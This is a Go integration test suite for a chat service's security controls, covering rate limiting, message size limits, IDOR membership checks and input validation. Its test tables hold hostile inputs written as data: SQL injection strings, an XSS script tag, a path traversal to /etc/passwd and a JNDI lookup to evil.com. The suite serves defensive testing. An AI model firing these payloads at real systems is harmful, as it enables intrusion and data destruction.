//go:build integration

package security

import (
	"context"
	"errors"
	"fmt"
	"slices"
	"strings"
	"testing"
	"time"

	"connectrpc.com/connect"
	v1 "github.com/mezalabs/meza/gen/meza/v1"
)

// The chat IP limiter (50/s, burst 50) must reject part, but not all, of a burst.
func TestNoRateLimitingOnChatService(t *testing.T) {
	ctx := context.Background()
	suffix := uniqueSuffix(t)
	user := registerUser(t, "rl_"+suffix)
	serverID := mustCreateServer(t, user.AccessToken)
	channelID := mustCreateChannel(t, user.AccessToken, serverID)

	chat := newChatClient()
	const messageCount = 100
	succeeded := 0
	rateLimited := 0

	// Isolate this intentional burst from neighboring tests on the same IP.
	// 50 tokens at 50/s refill in one second. No pacing inside the burst.
	time.Sleep(time.Second)
	t.Cleanup(func() { time.Sleep(time.Second) })
	start := time.Now()
	unexpected := 0
	for i := 0; i < messageCount; i++ {
		content := makeRandomBytes(t, 32)
		_, err := chat.SendMessage(ctx, authedRequest(user.AccessToken, &v1.SendMessageRequest{
			ChannelId:        channelID,
			EncryptedContent: content,
			Nonce:            uniqueSuffix(t),
		}))
		switch {
		case err == nil:
			succeeded++
		case errors.Is(err, errHTTP429):
			rateLimited++
		default:
			unexpected++
			t.Errorf("send %d: unexpected response: %v", i+1, err)
		}
	}
	elapsed := time.Since(start)
	t.Logf("%d sends in %s: success=%d HTTP429=%d unexpected=%d", messageCount, elapsed, succeeded, rateLimited, unexpected)
	// A full bucket can admit 50 immediately and 50 more in one second.
	// A slow runner with no 429 provides no evidence in either direction.
	if succeeded == messageCount && elapsed >= time.Second {
		t.Fatal("INCONCLUSIVE: offered load could fit the configured limiter; strict gate not verified")
	}
	if succeeded < 50 || succeeded > 50+int(elapsed/(20*time.Millisecond)) {
		t.Fatalf("admission count %d inconsistent with full 50-token bucket and 50/s refill", succeeded)
	}
	if rateLimited == 0 || succeeded+rateLimited != messageCount {
		t.Fatal("expected both successful sends and throttling, with every send accounted for")
	}
}

// Oversized ciphertext must reach the size check even on the direct chat RPC.
func TestSendMessageNoSizeLimit(t *testing.T) {
	ctx := context.Background()
	suffix := uniqueSuffix(t)
	user := registerUser(t, "sz_"+suffix)
	serverID := mustCreateServer(t, user.AccessToken)
	channelID := mustCreateChannel(t, user.AccessToken, serverID)

	chat := newChatClient()

	mustSendMessage(t, user.AccessToken, channelID, []byte("size control"))

	// Test with 1MB payload (well above gateway's 64KB limit).
	largeContent := make([]byte, 1<<20) // 1MB

	_, err := chat.SendMessage(ctx, authedRequest(user.AccessToken, &v1.SendMessageRequest{
		ChannelId:        channelID,
		EncryptedContent: largeContent,
		Nonce:            uniqueSuffix(t),
	}))
	requireRPCMessage(t, "SendMessage 1MB", err, connect.CodeInvalidArgument, "message content too large")

	// Test with 10MB payload.
	hugeContent := make([]byte, 10<<20) // 10MB
	_, err = chat.SendMessage(ctx, authedRequest(user.AccessToken, &v1.SendMessageRequest{
		ChannelId:        channelID,
		EncryptedContent: hugeContent,
		Nonce:            uniqueSuffix(t),
	}))
	requireRPCMessage(t, "SendMessage 10MB", err, connect.CodeInvalidArgument, "message content too large")
}

// TestIDORProfileChannelServer verifies that users cannot access resources
// in servers they are not members of.
//
// Severity: MEDIUM
// Finding: Some read endpoints may not properly check server membership,
// allowing information disclosure via IDOR (Insecure Direct Object Reference).
//
// Remediation: Ensure all read endpoints (GetServer, ListChannels, GetMessages)
// verify the caller is a member of the server/channel.
func TestIDORProfileChannelServer(t *testing.T) {
	ctx := context.Background()
	suffix := uniqueSuffix(t)

	// User A creates a server with a channel.
	userA := registerUser(t, "idor_a_"+suffix)
	serverID := mustCreateServer(t, userA.AccessToken)
	channelID := mustCreateChannel(t, userA.AccessToken, serverID)

	// User B is not a member.
	userB := registerUser(t, "idor_b_"+suffix)
	chat := newChatClient()

	// Prove the same read routes return the owned fixtures before accepting
	// the outsider denial. A blanket PermissionDenied is not a membership check.
	messageID := mustSendMessage(t, userA.AccessToken, channelID, []byte("member read control"))
	server, err := chat.GetServer(ctx, authedRequest(userA.AccessToken, &v1.GetServerRequest{ServerId: serverID}))
	if err != nil || server.Msg.GetServer().GetId() != serverID {
		t.Fatalf("member server read: %v", err)
	}
	channels, err := chat.ListChannels(ctx, authedRequest(userA.AccessToken, &v1.ListChannelsRequest{ServerId: serverID}))
	if err != nil || !slices.ContainsFunc(channels.Msg.Channels, func(c *v1.Channel) bool { return c.GetId() == channelID }) {
		t.Fatalf("member channel read: %v", err)
	}
	messages, err := chat.GetMessages(ctx, authedRequest(userA.AccessToken, &v1.GetMessagesRequest{ChannelId: channelID}))
	if err != nil || !slices.ContainsFunc(messages.Msg.Messages, func(m *v1.Message) bool { return m.GetId() == messageID }) {
		t.Fatalf("member message read: %v", err)
	}

	// Test 1: Can User B see User A's server?
	_, err = chat.GetServer(ctx, authedRequest(userB.AccessToken, &v1.GetServerRequest{
		ServerId: serverID,
	}))
	requireRPCCode(t, "non-member GetServer", err, connect.CodePermissionDenied)

	// Test 2: Can User B list channels?
	_, err = chat.ListChannels(ctx, authedRequest(userB.AccessToken, &v1.ListChannelsRequest{
		ServerId: serverID,
	}))
	requireRPCCode(t, "non-member ListChannels", err, connect.CodePermissionDenied)

	// Test 3: Can User B read messages?
	_, err = chat.GetMessages(ctx, authedRequest(userB.AccessToken, &v1.GetMessagesRequest{
		ChannelId: channelID,
	}))
	requireRPCCode(t, "non-member GetMessages", err, connect.CodePermissionDenied)
}

// Invalid names must reach validation; a valid control must still create a server.
func TestServerNameNoValidation(t *testing.T) {
	ctx := context.Background()
	suffix := uniqueSuffix(t)
	user := registerUser(t, "sn_"+suffix)
	chat := newChatClient()

	tests := []struct {
		name     string
		input    string
		wantFail bool
	}{
		{"empty name", "", true},
		{"whitespace only", "   ", true},
		{"10000 chars", strings.Repeat("A", 10000), true},
		{"XSS script tag", "<script>alert(1)</script>", true},
		{"null bytes", "test\x00server", true},
		{"valid name", "My Test Server", false},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			_, err := chat.CreateServer(ctx, authedRequest(user.AccessToken, &v1.CreateServerRequest{
				Name: tt.input,
			}))
			if tt.wantFail {
				requireRPCCode(t, "CreateServer", err, connect.CodeInvalidArgument)
			} else if err != nil {
				t.Errorf("Expected valid name %q to succeed, got: %v", tt.input, err)
			}
		})
	}
}

// Malformed search filters must be rejected or narrow the result set to nothing.
func TestSearchParameterSafety(t *testing.T) {
	ctx := context.Background()
	suffix := uniqueSuffix(t)
	user := registerUser(t, "sp_"+suffix)
	serverID := mustCreateServer(t, user.AccessToken)
	channelID := mustCreateChannel(t, user.AccessToken, serverID)

	// Without a matching control message, a server ignoring filters on an
	// empty channel would look indistinguishable from a safe search.
	messageID := mustSendMessage(t, user.AccessToken, channelID, []byte("search control"))
	chat := newChatClient()
	control, err := chat.SearchMessages(ctx, authedRequest(user.AccessToken, &v1.SearchMessagesRequest{ChannelId: &channelID, AuthorId: &user.UserID}))
	if err != nil {
		t.Fatalf("control search: %v", err)
	}
	if len(control.Msg.Messages) != 1 || control.Msg.Messages[0].Id != messageID {
		t.Fatal("missing search control message")
	}

	injectionPayloads := []string{
		"'; DROP TABLE messages;--",
		"1 OR 1=1",
		"ALLOW FILTERING",
		"\x00\x00\x00",
		strings.Repeat("A", 10000),
		"${jndi:ldap://evil.com}",
		"01HZXXXXXXXXXXXXXXXXXXXXXXX", // malformed ULID
	}

	// Two reads per case; the search-specific budget is 5 requests/10s.
	// Start a fresh window after each four reads instead of retrying a 429.
	for i, payload := range injectionPayloads {
		if i > 0 && i%2 == 0 {
			time.Sleep(10 * time.Second)
		}
		for _, field := range []string{"author_id", "before_id"} {
			t.Run(fmt.Sprintf("%s_%d", field, i), func(t *testing.T) {
				query := &v1.SearchMessagesRequest{ChannelId: &channelID}
				if field == "author_id" {
					query.AuthorId = &payload
				} else {
					query.BeforeId = &payload
				}
				resp, err := chat.SearchMessages(ctx, authedRequest(user.AccessToken, query))
				if field == "before_id" || err != nil {
					requireRPCCode(t, "SearchMessages", err, connect.CodeInvalidArgument)
				} else if len(resp.Msg.Messages) != 0 || resp.Msg.HasMore {
					t.Fatal("expected empty search result")
				}
			})
		}
	}
}

func TestInviteCodeInjection(t *testing.T) {
	ctx := context.Background()
	suffix := uniqueSuffix(t)
	user := registerUser(t, "inv_"+suffix)
	chat := newChatClient()

	owner := registerUser(t, "inv_owner_"+suffix)
	serverID := mustCreateServer(t, owner.AccessToken)
	joined, err := chat.JoinServer(ctx, authedRequest(user.AccessToken, &v1.JoinServerRequest{InviteCode: mustCreateInvite(t, owner.AccessToken, serverID)}))
	if err != nil {
		t.Fatalf("valid invite: %v", err)
	}
	if joined.Msg.GetServer().GetId() != serverID {
		t.Fatal("valid invite joined wrong server")
	}

	injectionPayloads := []string{
		"'; DROP TABLE invites;--",
		"1 OR 1=1",
		"../../../etc/passwd",
		"{{template}}",
		"${jndi:ldap://evil.com}",
	}

	for i, payload := range injectionPayloads {
		t.Run(fmt.Sprintf("invite_%d", i), func(t *testing.T) {
			_, err := chat.JoinServer(ctx, authedRequest(user.AccessToken, &v1.JoinServerRequest{
				InviteCode: payload,
			}))
			requireRPCCode(t, "JoinServer", err, connect.CodeNotFound, connect.CodeInvalidArgument)
		})
	}
}
